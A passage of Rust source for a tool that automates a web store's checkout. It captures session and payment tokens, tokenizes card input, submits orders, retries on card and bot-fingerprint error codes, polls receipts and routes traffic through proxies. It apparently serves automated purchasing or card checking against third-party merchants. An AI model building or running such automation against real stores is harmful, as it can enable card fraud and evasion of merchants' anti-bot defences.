    pub session_token_captured: bool,
    pub queue_token_captured: bool,
    pub checkout_build_id_captured: bool,
    pub vault_session_id_captured: bool,
    pub receipt_id_captured: bool,
    pub payment_method_identifier_captured: bool,
    pub identification_signature_captured: bool,
}

impl fmt::Debug for CapturedFields {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("CapturedFields")
            .field("final_url", &redact_option(&self.final_url))
            .field("checkout_url", &redact_option(&self.checkout_url))
            .field("checkout_id", &redact_option(&self.checkout_id))
            .field(
                "checkout_token_param",
                &redact_option(&self.checkout_token_param),
            )
            .field(
                "checkout_url_token",
                &redact_option(&self.checkout_url_token),
            )
            .field("rctx", &redact_option(&self.rctx))
            .field(
                "session_token_refresh",
                &redact_option(&self.session_token_refresh),
            )
            .field("source_token", &redact_option(&self.source_token))
            .field("commit_sha", &redact_option(&self.commit_sha))
            .field("hosted_fields_url", &redact_option(&self.hosted_fields_url))
            .field("card_fields_url", &redact_option(&self.card_fields_url))
            .field("pci_sessions_url", &redact_option(&self.pci_sessions_url))
            .field("vault_domain", &redact_option(&self.vault_domain))
            .field("receipt_poll_delay_ms", &self.receipt_poll_delay_ms)
            .field(
                "payment_flexibility_terms_id",
                &redact_option(&self.payment_flexibility_terms_id),
            )
            .field(
                "transformer_fingerprint_v2",
                &redact_option(&self.transformer_fingerprint_v2),
            )
            .field("checkpoint_data", &redact_option(&self.checkpoint_data))
            .field(
                "submit_result_type",
                &redact_option(&self.submit_result_type),
            )
            .field("submit_status", &redact_option(&self.submit_status))
            .field(
                "submit_receipt_type",
                &redact_option(&self.submit_receipt_type),
            )
            .field(
                "submit_first_error_code",
                &redact_option(&self.submit_first_error_code),
            )
            .field("poll_receipt_type", &redact_option(&self.poll_receipt_type))
            .field("poll_error_type", &redact_option(&self.poll_error_type))
            .field("action_type", &redact_option(&self.action_type))
            .field("action_offer_type", &redact_option(&self.action_offer_type))
            .field(
                "action_challenge_type",
                &redact_option(&self.action_challenge_type),
            )
            .field(
                "processing_error_code",
                &redact_option(&self.processing_error_code),
            )
            .field(
                "poll_graphql_error_code",
                &redact_option(&self.poll_graphql_error_code),
            )
            .field(
                "pci_sessions_error",
                &redact_option(&self.pci_sessions_error),
            )
            .field(
                "has_offsite_payment_method",
                &self.has_offsite_payment_method,
            )
            .field("recovery_action_present", &!self.recovery_action.is_null())
            .field("captcha_required", &self.captcha_required)
            .finish()
    }
}

impl fmt::Display for CapturedFields {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

// ---------------------------------------------------------------------------
// Submission diagnostics, poll planning, product selection
// ---------------------------------------------------------------------------

/// Safe-to-log submission diagnostics: submit result `__typename` and the
/// first error `code` only. Localized `message`/description/PII are never
/// extracted.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SubmitDiagnostic {
    pub submit_typename: Option<String>,
    pub first_error_code: Option<String>,
}

impl SubmitDiagnostic {
    pub fn from_response(value: &Value) -> Self {
        let root = value.get("data").unwrap_or(value);
        let submit = root
            .get("submitForCompletion")
            .or_else(|| find_json_value(root, "submitForCompletion"))
            .unwrap_or(root);
        let submit_typename = submit
            .get("__typename")
            .and_then(Value::as_str)
            .and_then(sanitize_diagnostic_typename);

        let first_error_code = [
            value.get("errors").and_then(Value::as_array),
            root.get("errors").and_then(Value::as_array),
            submit.get("errors").and_then(Value::as_array),
        ]
        .into_iter()
        .flatten()
        .find_map(|errors| errors.iter().find_map(extract_error_code_from_object))
        .or_else(|| {
            submit
                .get("processingError")
                .filter(|error| !error.is_null())
                .and_then(extract_error_code_from_object)
        })
        .or_else(|| {
            submit
                .get("receipt")
                .and_then(|receipt| receipt.get("processingError"))
                .filter(|error| !error.is_null())
                .and_then(extract_error_code_from_object)
        })
        .or_else(|| {
            submit.get("reason").and_then(|reason| match reason {
                Value::String(text) => sanitize_diagnostic_code(text),
                Value::Object(_) => extract_error_code_from_object(reason),
                _ => None,
            })
        });

        Self {
            submit_typename,
            first_error_code,
        }
    }

    pub fn from_fields(captured: &CapturedFields) -> Self {
        Self {
            submit_typename: captured.submit_result_type.clone(),
            first_error_code: captured.submit_first_error_code.clone(),
        }
    }
}

pub fn extract_submit_diagnostic(value: &Value) -> SubmitDiagnostic {
    SubmitDiagnostic::from_response(value)
}

// ---------------------------------------------------------------------------
// Submit recovery loop (minimal Go/ap.py parity, max 3 attempts total)
// ---------------------------------------------------------------------------

/// Hard cap on total submit attempts (1 initial + up to 2 retries).
pub const MAX_SUBMIT_RECOVERY_ATTEMPTS: usize = 3;

/// Recovery action selected from `SubmitRejected` error codes.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum SubmitRecoveryAction {
    None,
    RetryToken,
    RefreshFlexId,
    RefreshPaymentMethod,
    RefreshTransformerFingerprint,
    RefreshTaxes,
    ReproposeDelivery,
    RetokenizeCard,
    Fail,
}

impl SubmitRecoveryAction {
    pub fn as_str(self) -> &'static str {
        match self {
            SubmitRecoveryAction::None => "NONE",
            SubmitRecoveryAction::RetryToken => "RETRY_TOKEN",
            SubmitRecoveryAction::RefreshFlexId => "REFRESH_FLEX_ID",
            SubmitRecoveryAction::RefreshPaymentMethod => "REFRESH_PAYMENT_METHOD",
            SubmitRecoveryAction::RefreshTransformerFingerprint => {
                "REFRESH_TRANSFORMER_FINGERPRINT"
            }
            SubmitRecoveryAction::RefreshTaxes => "REFRESH_TAXES",
            SubmitRecoveryAction::ReproposeDelivery => "REPROPOSE_DELIVERY",
            SubmitRecoveryAction::RetokenizeCard => "RETOKENIZE_CARD",
            SubmitRecoveryAction::Fail => "FAIL",
        }
    }

    pub fn is_retryable(self) -> bool {
        !matches!(
            self,
            SubmitRecoveryAction::None | SubmitRecoveryAction::Fail
        )
    }
}

/// Safe recovery report (no localized messages or raw PII).
#[derive(Debug, Clone, Default, PartialEq)]
pub struct SubmitRecoveryReport {
    pub attempts: usize,
    pub retries: usize,
    pub last_result_type: Option<String>,
    pub last_error_code: Option<String>,
    /// Sanitized summary of the last submit response (`__typename`,
    /// `receiptType`, and error code list only).
    pub final_json: Option<Value>,
}

/// Safe diagnostics for [`DynamicSession::run_ap_proposal_flow`].
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ApProposalFlowReport {
    pub shipping_result_type: Option<String>,
    pub delivery_result_type: Option<String>,
    pub checkpoint_data_captured: bool,
    pub transformer_fingerprint_captured: bool,
    pub payment_flexibility_terms_id_captured: bool,
    pub delivery_handle_captured: bool,
    pub payment_method_identifier_captured: bool,
    pub last_error_code: Option<String>,
}

/// Return `Some(reason)` when an AP proposal flow report/context is not safe to
/// continue into PCI tokenization and submit. Keeps proposal/bot errors
/// retryable by callers without submitting stale/placeholder state.
pub fn ap_proposal_flow_block_reason(
    report: &ApProposalFlowReport,
    ctx: &FlowContext,
) -> Option<String> {
    if let Some(code) = report
        .last_error_code
        .as_deref()
        .map(str::trim)
        .filter(|code| !code.is_empty())
    {
        if classify_ap_proposal_recovery(&[code.to_string()]) == ApProposalRecoveryAction::Fail {
            return Some(code.to_string());
        }
    }
    let shipping_ok = report.shipping_result_type.as_deref() == Some("NegotiationResultAvailable");
    let delivery_ok = report.delivery_result_type.as_deref() == Some("NegotiationResultAvailable");
    if !shipping_ok || !delivery_ok {
        return Some(
            report
                .last_error_code
                .clone()
                .filter(|code| !code.trim().is_empty())
                .unwrap_or_else(|| "site error: proposal unavailable".to_string()),
        );
    }
    if is_placeholder_value(&ctx.delivery_handle) {
        return Some(
            report
                .last_error_code
                .clone()
                .filter(|code| !code.trim().is_empty())
                .unwrap_or_else(|| "site error: missing delivery handle".to_string()),
        );
    }
    if is_placeholder_value(&ctx.payment_method_identifier) {
        return Some(
            report
                .last_error_code
                .clone()
                .filter(|code| !code.trim().is_empty())
                .unwrap_or_else(|| "site error: missing payment method".to_string()),
        );
    }
    None
}

/// Pure submit-error classifier. Mirrors Go `classifySubmitErrors` plus
/// `INVALID_SESSION_TOKEN` -> fresh-token retry; definitive bank/card/bot
/// codes always map to `Fail`.
pub fn classify_submit_recovery_codes(codes: &[String]) -> SubmitRecoveryAction {
    let normalized: Vec<String> = codes
        .iter()
        .map(|code| code.trim().to_ascii_uppercase())
        .filter(|code| !code.is_empty())
        .collect();
    if normalized.is_empty() {
        return SubmitRecoveryAction::None;
    }
    if normalized
        .iter()
        .any(|code| code == "TOOMANYREQUESTS" || code == "THROTTLED")
    {
        return SubmitRecoveryAction::RetryToken;
    }
    if normalized
        .iter()
        .any(|code| code == "WAITING_PENDING_TERMS")
    {
        return SubmitRecoveryAction::RetryToken;
    }

    let first = normalized[0].as_str();
    match first {
        "PAYMENTS_PAYMENT_FLEXIBILITY_TERMS_ID_MISMATCH" => SubmitRecoveryAction::RefreshFlexId,
        "INVALID_PAYMENT_METHOD" => SubmitRecoveryAction::RefreshPaymentMethod,
        "ARTIFACT_DISSATISFACTION" => SubmitRecoveryAction::RefreshTransformerFingerprint,
        "TAX_NEW_TAX_MUST_BE_ACCEPTED" => SubmitRecoveryAction::RefreshTaxes,
        "PAYMENTS_TERMS_CHANGED"
        | "DELIVERY_STRATEGY_CONDITIONS_NOT_SATISFIED"
        | "DELIVERY_DELIVERY_LINE_DETAIL_CHANGED" => SubmitRecoveryAction::ReproposeDelivery,
        "PAYMENTS_CREDIT_CARD_SESSION_ID" | "MISSING_CREDIT_CARD_SESSION_INFORMATION" => {
            SubmitRecoveryAction::RetokenizeCard
        }
        "PAYMENTS_METHOD"
        | "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE"
        | "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE"
        | "INVALID_SESSION_TOKEN" => SubmitRecoveryAction::RetryToken,
        _ => SubmitRecoveryAction::Fail,
    }
}

/// Extract safe machine-readable submit/negotiate error codes in response
/// order. Localized messages are ignored.
pub fn extract_submit_recovery_codes(value: &Value) -> Vec<String> {
    let root = value.get("data").unwrap_or(value);
    let submit = root
        .get("submitForCompletion")
        .or_else(|| find_json_value(root, "submitForCompletion"));
    let errors = submit
        .and_then(|submit| submit.get("errors"))
        .and_then(Value::as_array)
        .or_else(|| {
            root.get("errors")
                .and_then(Value::as_array)
                .filter(|errors| !errors.is_empty())
        })
        .or_else(|| {
            value
                .get("errors")
                .and_then(Value::as_array)
                .filter(|errors| !errors.is_empty())
        })
        .or_else(|| {
            root.get("session")
                .and_then(|session| session.get("negotiate"))
                .and_then(|negotiate| negotiate.get("errors"))
                .and_then(Value::as_array)
        });
    let mut codes = Vec::new();
    if let Some(errors) = errors {
        for error in errors {
            if let Some(code) = extract_error_code_from_object(error) {
                let normalized = code.trim().to_ascii_uppercase();
                if !normalized.is_empty() && !codes.contains(&normalized) {
                    codes.push(normalized);
                }
            }
        }
    }
    codes
}

struct SubmitAttemptAnalysis {
    result_type: Option<String>,
    first_error_code: Option<String>,
    retry_action: Option<SubmitRecoveryAction>,
    safe_json: Value,
}

fn analyze_submit_attempt(value: &Value) -> SubmitAttemptAnalysis {
    let diagnostic = SubmitDiagnostic::from_response(value);
    let root = value.get("data").unwrap_or(value);
    let submit = root
        .get("submitForCompletion")
        .or_else(|| find_json_value(root, "submitForCompletion"));
    let result_type = submit
        .and_then(|submit| submit.get("__typename"))
        .and_then(json_as_string)
        .or_else(|| diagnostic.submit_typename.clone());
    let receipt_type = submit
        .and_then(|submit| submit.get("receipt"))
        .and_then(|receipt| receipt.get("__typename"))
        .and_then(json_as_string);
    let error_codes = extract_submit_recovery_codes(value);
    let mut first_error_code = error_codes.first().cloned().or_else(|| {
        diagnostic
            .first_error_code
            .as_deref()
            .and_then(sanitize_diagnostic_code)
    });

    let mut retry_action = None;
    match result_type.as_deref() {
        Some("SubmitSuccess")
        | Some("SubmittedForCompletion")
        | Some("SubmitAlreadyAccepted")
        | Some("SubmitSuccessWithReceipt") => {}
        Some("Throttled") => {
            if first_error_code.is_none() {
                first_error_code = Some("THROTTLED".to_string());
            }
            retry_action = Some(SubmitRecoveryAction::RetryToken);
        }
        Some("TooManyRequests") => {
            if first_error_code.is_none() {
                first_error_code = Some("TOOMANYREQUESTS".to_string());
            }
            retry_action = Some(SubmitRecoveryAction::RetryToken);
        }
        Some("CheckpointDenied") => {
            if first_error_code.is_none() {
                first_error_code = Some("CHECKPOINT_REQUIRED".to_string());
            }
        }
        Some("SubmitRejected") => {
            let action = classify_submit_recovery_codes(&error_codes);
            if action.is_retryable() {
                retry_action = Some(action);
            }
        }
        None => {
            if !error_codes.is_empty() {
                let action = classify_submit_recovery_codes(&error_codes);
                if action.is_retryable() {
                    retry_action = Some(action);
                }
            }
        }
        _ => {}
    }

    let mut safe = serde_json::Map::new();
    if let Some(result_type) = &result_type {
        safe.insert("__typename".to_string(), json!(result_type));
    }
    if let Some(receipt_type) = receipt_type {
        safe.insert("receiptType".to_string(), json!(receipt_type));
    }
    if !error_codes.is_empty() {
        safe.insert("errorCodes".to_string(), json!(error_codes));
    }

    SubmitAttemptAnalysis {
        result_type,
        first_error_code,
        retry_action,
        safe_json: Value::Object(safe),
    }
}

trait SubmitRecoveryTransport {
    fn fresh_attempt_token(&mut self) -> String;
    fn submit_attempt<'a>(
        &'a mut self,
    ) -> std::pin::Pin<Box<dyn std::future::Future<Output = Result<Value>> + Send + 'a>>;
    fn apply_submit_recovery(&mut self, action: SubmitRecoveryAction, response: &Value);
}

async fn drive_submit_recovery<T: SubmitRecoveryTransport>(
    transport: &mut T,
    max_attempts: usize,
) -> Result<SubmitRecoveryReport> {
    let effective = max_attempts.clamp(1, MAX_SUBMIT_RECOVERY_ATTEMPTS);
    let mut attempts = 0usize;
    let mut retries = 0usize;
    let mut last_result_type = None;
    let mut last_error_code = None;
    let mut final_json = None;

    loop {
        if attempts >= effective {
            break;
        }
        let _fresh_token = transport.fresh_attempt_token();
        let response = transport.submit_attempt().await?;
        attempts += 1;

        let analysis = analyze_submit_attempt(&response);
        last_result_type = analysis.result_type;
        last_error_code = analysis.first_error_code;
        final_json = Some(analysis.safe_json);

        let Some(action) = analysis.retry_action else {
            break;
        };
        if !action.is_retryable() || attempts >= effective {
            break;
        }
        transport.apply_submit_recovery(action, &response);
        retries += 1;
    }

    Ok(SubmitRecoveryReport {
        attempts,
        retries,
        last_result_type,
        last_error_code,
        final_json,
    })
}

fn extract_error_code_from_object(error: &Value) -> Option<String> {
    let raw = error
        .get("extensions")
        .and_then(|extensions| {
            extensions
                .get("code")
                .or_else(|| extensions.get("errorCode"))
                .or_else(|| extensions.get("error_code"))
        })
        .or_else(|| error.get("code"))
        .and_then(Value::as_str)?;
    sanitize_diagnostic_code(raw)
}

fn sanitize_diagnostic_code(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 64 {
        return None;
    }
    let valid = trimmed
        .chars()
        .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '_' | '-' | '.'));
    if !valid || !trimmed.chars().any(|ch| ch.is_ascii_alphanumeric()) {
        return None;
    }
    Some(trimmed.to_string())
}

fn sanitize_diagnostic_typename(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.len() > 64 {
        return None;
    }
    if !trimmed
        .chars()
        .all(|ch| ch.is_ascii_alphanumeric() || ch == '_')
    {
        return None;
    }
    Some(trimmed.to_string())
}

/// Polling budget constants; pollDelay is honored but bounded.
pub const MAX_POLL_ATTEMPTS: usize = 8;
pub const MAX_POLL_DELAY_MS: u64 = 5_000;
pub const DEFAULT_POLL_DELAY_MS: u64 = 500;

/// Pure poll-loop decision.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum PollDecision {
    Continue,
    Completed,
    ActionRequired,
    CaptchaRequired,
    Failed,
    MaxAttempts,
}

impl PollDecision {
    pub fn is_terminal(self) -> bool {
        !matches!(self, PollDecision::Continue)
    }

    pub fn as_str(self) -> &'static str {
        match self {
            PollDecision::Continue => "CONTINUE",
            PollDecision::Completed => "COMPLETED",
            PollDecision::ActionRequired => "ACTION_REQUIRED",
            PollDecision::CaptchaRequired => "CAPTCHA_REQUIRED",
            PollDecision::Failed => "FAILED",
            PollDecision::MaxAttempts => "MAX_ATTEMPTS",
        }
    }
}

impl fmt::Display for PollDecision {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.write_str(self.as_str())
    }
}

/// Clamp a `pollDelay` in milliseconds to [`MAX_POLL_DELAY_MS`].
pub fn clamp_poll_delay_ms(delay_ms: u64) -> u64 {
    delay_ms.min(MAX_POLL_DELAY_MS)
}

/// Resolve an optional captured `pollDelay` (default 500ms) and clamp it.
pub fn poll_delay_ms(delay_ms: Option<u64>) -> u64 {
    clamp_poll_delay_ms(delay_ms.unwrap_or(DEFAULT_POLL_DELAY_MS))
}

fn is_charged_receipt_type(receipt: &str) -> bool {
    matches!(
        receipt.trim().to_ascii_lowercase().as_str(),
        "processedreceipt"
            | "completedreceipt"
            | "successreceipt"
            | "successfulreceipt"
            | "approvedreceipt"
    )
}

fn is_failed_receipt_type(receipt: &str) -> bool {
    matches!(
        receipt.trim().to_ascii_lowercase().as_str(),
        "failedreceipt" | "declinedreceipt" | "rejectedreceipt"
    )
}

fn poll_decision_from_parts(
    receipt_type: Option<&str>,
    processing_error_code: Option<&str>,
    captcha_required: bool,
    attempts_done: usize,
    max_attempts: usize,
) -> PollDecision {
    let effective_max = max_attempts.min(MAX_POLL_ATTEMPTS);
    let code_is_captcha = processing_error_code
        .map(|code| code.trim().eq_ignore_ascii_case("CAPTCHA_REQUIRED"))
        .unwrap_or(false);
    if captcha_required || code_is_captcha {
        return PollDecision::CaptchaRequired;
    }
    if let Some(receipt_type) = receipt_type {
        if is_charged_receipt_type(receipt_type) {
            return PollDecision::Completed;
        }
        if receipt_type
            .trim()
            .eq_ignore_ascii_case("ActionRequiredReceipt")
        {
            return PollDecision::ActionRequired;
        }
        if is_failed_receipt_type(receipt_type) {
            return PollDecision::Failed;
        }
    }
    if processing_error_code
        .map(|code| !code.trim().is_empty())
        .unwrap_or(false)
    {
        return PollDecision::Failed;
    }
    if effective_max == 0 || attempts_done >= effective_max {
        return PollDecision::MaxAttempts;
    }
    PollDecision::Continue
}

/// Decide whether another poll should follow based on the current poll-state
/// values. Terminal receipt types, `CAPTCHA_REQUIRED`, or exhausted attempts
/// stop the loop.
pub fn poll_decision(
    receipt_type: Option<&str>,
    processing_error_code: Option<&str>,
    captcha_required: bool,
    attempts_done: usize,
    max_attempts: usize,
) -> PollDecision {
    poll_decision_from_parts(
        receipt_type,
        processing_error_code,
        captcha_required,
        attempts_done,
        max_attempts,
    )
}

pub fn poll_should_continue(
    receipt_type: Option<&str>,
    processing_error_code: Option<&str>,
    captcha_required: bool,
    attempts_done: usize,
    max_attempts: usize,
) -> bool {
    poll_decision_from_parts(
        receipt_type,
        processing_error_code,
        captcha_required,
        attempts_done,
        max_attempts,
    ) == PollDecision::Continue
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct PollPlan {
    pub decision: PollDecision,
    pub delay_ms: u64,
    pub next_attempt: usize,
    pub attempts_done: usize,
    pub max_attempts: usize,
}

/// Plan the next poll step using captured fields. `max_attempts` is capped at
/// [`MAX_POLL_ATTEMPTS`] (8), and continue delays are clamped to 5 seconds.
pub fn plan_poll(captured: &CapturedFields, attempts_done: usize, max_attempts: usize) -> PollPlan {
    let effective_max = max_attempts.min(MAX_POLL_ATTEMPTS);
    let decision =
        if captured.poll_receipt_type.is_none() && captured.poll_graphql_error_code.is_some() {
            PollDecision::Failed
        } else {
            poll_decision_from_parts(
                captured.poll_receipt_type.as_deref(),
                captured.processing_error_code.as_deref(),
                captured.captcha_required,
                attempts_done,
                effective_max,
            )
        };
    let delay_ms = if decision == PollDecision::Continue {
        poll_delay_ms(captured.receipt_poll_delay_ms)
    } else {
        0
    };
    PollPlan {
        decision,
        delay_ms,
        next_attempt: attempts_done.saturating_add(1),
        attempts_done,
        max_attempts: effective_max,
    }
}

/// Response metadata captured for every hop (including redirects).
#[derive(Clone)]
pub struct ResponseMeta {
    pub url: Url,
    pub status: u16,
    pub content_type: Option<String>,
    pub location: Option<String>,
    pub set_cookie_count: usize,
    pub captured_session_token: bool,
    pub captured_build_id: bool,
}

impl fmt::Debug for ResponseMeta {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("ResponseMeta")
            .field("url", &redacted_url(&self.url))
            .field("status", &self.status)
            .field("content_type", &self.content_type)
            .field("location", &redact_option(&self.location))
            .field("set_cookie_count", &self.set_cookie_count)
            .field("captured_session_token", &self.captured_session_token)
            .field("captured_build_id", &self.captured_build_id)
            .finish()
    }
}

impl fmt::Display for ResponseMeta {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

/// A followed redirect hop.
#[derive(Clone)]
pub struct RedirectHop {
    pub from_url: Url,
    pub to_url: Url,
    pub status: u16,
    pub location: String,
    pub set_cookie_count: usize,
}

impl fmt::Debug for RedirectHop {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("RedirectHop")
            .field("from_url", &redacted_url(&self.from_url))
            .field("to_url", &redacted_url(&self.to_url))
            .field("status", &self.status)
            .field("location", &"<redacted>")
            .field("set_cookie_count", &self.set_cookie_count)
            .finish()
    }
}

impl fmt::Display for RedirectHop {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

/// Summary returned by [`DynamicSession::capture_response_headers`].
#[derive(Clone, Default)]
pub struct HeaderCaptureSummary {
    pub set_cookie_applied: usize,
    pub captured_session_token: bool,
    pub captured_build_id: bool,
    pub location: Option<String>,
}

impl fmt::Debug for HeaderCaptureSummary {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("HeaderCaptureSummary")
            .field("set_cookie_applied", &self.set_cookie_applied)
            .field("captured_session_token", &self.captured_session_token)
            .field("captured_build_id", &self.captured_build_id)
            .field("location", &self.location.as_ref().map(|_| "<redacted>"))
            .finish()
    }
}

impl fmt::Display for HeaderCaptureSummary {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

/// Captured response returned by the dynamic redirect follower. Headers are
/// recorded before the body is read; bytes are read exactly once.
#[derive(Clone)]
pub struct CapturedResponse {
    pub status: StatusCode,
    pub final_url: Url,
    pub headers: HeaderMap,
    pub body_bytes: Vec<u8>,
    pub redirects: Vec<RedirectHop>,
}

impl CapturedResponse {
    pub fn text(&self) -> String {
        String::from_utf8_lossy(&self.body_bytes).into_owned()
    }

    pub fn json(&self) -> Result<Value> {
        Ok(serde_json::from_slice(&self.body_bytes)?)
    }

    pub fn body_bytes(&self) -> &[u8] {
        &self.body_bytes
    }
}

impl fmt::Debug for CapturedResponse {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("CapturedResponse")
            .field("status", &self.status.as_u16())
            .field("final_url", &redacted_url(&self.final_url))
            .field("header_count", &self.headers.len())
            .field("body_bytes", &self.body_bytes.len())
            .field("redirects", &self.redirects.len())
            .finish()
    }
}

impl fmt::Display for CapturedResponse {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

/// Copy snapshot of captured session IDs and redacted cookie metadata.
#[derive(Clone)]
pub struct SessionSnapshot {
    pub checkout_id: String,
    pub checkout_token_param: String,
    pub checkout_url_token: Option<String>,
    pub rctx: String,
    pub session_token: String,
    pub session_token_refresh: Option<String>,
    pub queue_token: String,
    pub stable_id: String,
    pub checkout_build_id: String,
    pub source_token: Option<String>,
    pub commit_sha: Option<String>,
    pub pci_host: String,
    pub pci_build_segment: String,
    pub hosted_fields_url: Option<String>,
    pub pci_sessions_url: Option<String>,
    pub vault_domain: Option<String>,
    pub identification_signature: String,
    pub payment_session_scope: String,
    pub vault_session_id: String,
    pub delivery_handle: String,
    pub signed_handle: String,
    pub payment_method_identifier: String,
    pub currency: String,
    pub attempt_token: String,
    pub receipt_id: String,
    pub final_url: Option<String>,
    pub checkout_url: Option<String>,
    pub submit_result_type: Option<String>,
    pub submit_status: Option<String>,
    pub submit_receipt_type: Option<String>,
    pub receipt_poll_delay_ms: Option<u64>,
    pub poll_receipt_type: Option<String>,
    pub poll_error_type: Option<String>,
    pub processing_error_code: Option<String>,
    pub has_offsite_payment_method: Option<bool>,
    pub recovery_action: Value,
    pub captcha_required: bool,
    pub cookies: Vec<RedactedCookie>,
}

impl fmt::Debug for SessionSnapshot {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("SessionSnapshot")
            .field("checkout_id", &redact_str(&self.checkout_id))
            .field(
                "checkout_token_param",
                &redact_str(&self.checkout_token_param),
            )
            .field(
                "checkout_url_token",
                &redact_option(&self.checkout_url_token),
            )
            .field("rctx", &redact_str(&self.rctx))
            .field("session_token", &redact_str(&self.session_token))
            .field(
                "session_token_refresh",
                &redact_option(&self.session_token_refresh),
            )
            .field("queue_token", &redact_str(&self.queue_token))
            .field("stable_id", &redact_str(&self.stable_id))
            .field("checkout_build_id", &redact_str(&self.checkout_build_id))
            .field("source_token", &redact_option(&self.source_token))
            .field("commit_sha", &redact_option(&self.commit_sha))
            .field("pci_host", &redact_str(&self.pci_host))
            .field("pci_build_segment", &redact_str(&self.pci_build_segment))
            .field("hosted_fields_url", &redact_option(&self.hosted_fields_url))
            .field("pci_sessions_url", &redact_option(&self.pci_sessions_url))
            .field("vault_domain", &redact_option(&self.vault_domain))
            .field(
                "identification_signature",
                &redact_str(&self.identification_signature),
            )
            .field(
                "payment_session_scope",
                &redact_str(&self.payment_session_scope),
            )
            .field("vault_session_id", &redact_str(&self.vault_session_id))
            .field("delivery_handle", &redact_str(&self.delivery_handle))
            .field("signed_handle", &redact_str(&self.signed_handle))
            .field(
                "payment_method_identifier",
                &redact_str(&self.payment_method_identifier),
            )
            .field("currency", &self.currency)
            .field("attempt_token", &redact_str(&self.attempt_token))
            .field("receipt_id", &redact_str(&self.receipt_id))
            .field("final_url", &redact_option(&self.final_url))
            .field("checkout_url", &redact_option(&self.checkout_url))
            .field("submit_result_type", &self.submit_result_type)
            .field("submit_status", &self.submit_status)
            .field("submit_receipt_type", &self.submit_receipt_type)
            .field("receipt_poll_delay_ms", &self.receipt_poll_delay_ms)
            .field("poll_receipt_type", &self.poll_receipt_type)
            .field("poll_error_type", &self.poll_error_type)
            .field("processing_error_code", &self.processing_error_code)
            .field(
                "has_offsite_payment_method",
                &self.has_offsite_payment_method,
            )
            .field("recovery_action_present", &!self.recovery_action.is_null())
            .field("captcha_required", &self.captcha_required)
            .field("cookies", &self.cookies)
            .finish()
    }
}

impl fmt::Display for SessionSnapshot {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

/// Safe summary with no raw cookie/token values.
#[derive(Debug, Clone)]
pub struct RedactedSessionState {
    pub cookies: Vec<RedactedCookie>,
    pub cookie_count: usize,
    pub redirect_count: usize,
    pub observation_count: usize,
    pub has_checkout_id: bool,
    pub has_checkout_token: bool,
    pub has_session_token: bool,
    pub has_session_token_refresh: bool,
    pub has_queue_token: bool,
    pub has_checkout_build_id: bool,
    pub has_source_token: bool,
    pub has_vault_session_id: bool,
    pub has_receipt_id: bool,
    pub has_payment_method_identifier: bool,
    pub has_identification_signature: bool,
    pub captcha_required: bool,
}

impl fmt::Display for RedactedSessionState {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        fmt::Debug::fmt(self, f)
    }
}

/// Stateful runtime session that owns its client, cookie jar, redirect
/// history, response metadata and captured flow fields.
#[derive(Clone)]
pub struct DynamicSession {
    client: Client,
    ctx: FlowContext,
    proxy_redacted: Option<String>,
    jar: CapturedCookieJar,
    redirect_history: Vec<RedirectHop>,
    response_meta: Vec<ResponseMeta>,
    captured: CapturedFields,
    attempt_token_override: Option<String>,
    attempt_token_generated: bool,
    last_checkout_html: Option<String>,
    last_card: Option<CardInput>,
}

/// Alias matching the alternate name requested by callers.
pub type CapturedSession = DynamicSession;

/// Strictly parsed proxy configuration. Credentials are never printed by
/// `Debug`/`Display`; use [`ProxyConfig::normalized_url`] only when handing the
/// full credentialed URL to a request layer.
#[derive(Clone, PartialEq, Eq)]
pub struct ProxyConfig {
    scheme: String,
    host: String,
    port: u16,
    username: Option<String>,
    password: Option<String>,
}

impl ProxyConfig {
    /// Parse a proxy from one of the supported formats:
    /// `scheme://[user[:pass]@]host:port`, `scheme://host:port:user:pass`,
    /// `host:port`, `host:port:user:pass`, `user:pass@host:port`, or
    /// whitespace-separated `user pass host port`. Empty/whitespace-only input is rejected here;
    /// [`ProxyConfig::parse_optional`] maps that to `None`.
    pub fn parse(raw: &str) -> Result<Self> {
        let trimmed = raw.trim();
        if trimmed.is_empty() {
            return Err(invalid_input_error("proxy must not be empty"));
        }
        if trimmed.chars().any(char::is_control) {
            return Err(invalid_input_error(
                "proxy must not contain control characters or line breaks",
            ));
        }
        if trimmed.contains("://") {
            return Self::parse_scheme_url(trimmed);
        }
        if trimmed.contains('@') {
            if trimmed.chars().any(char::is_whitespace) {
                return Err(invalid_input_error(
                    "proxy with credentials must not contain whitespace",
                ));
            }
            return Self::parse_authority("http", trimmed, false);
        }
        if trimmed.chars().any(char::is_whitespace) {
            let parts: Vec<&str> = trimmed.split_whitespace().collect();
            if parts.len() != 4 {
                return Err(invalid_input_error(
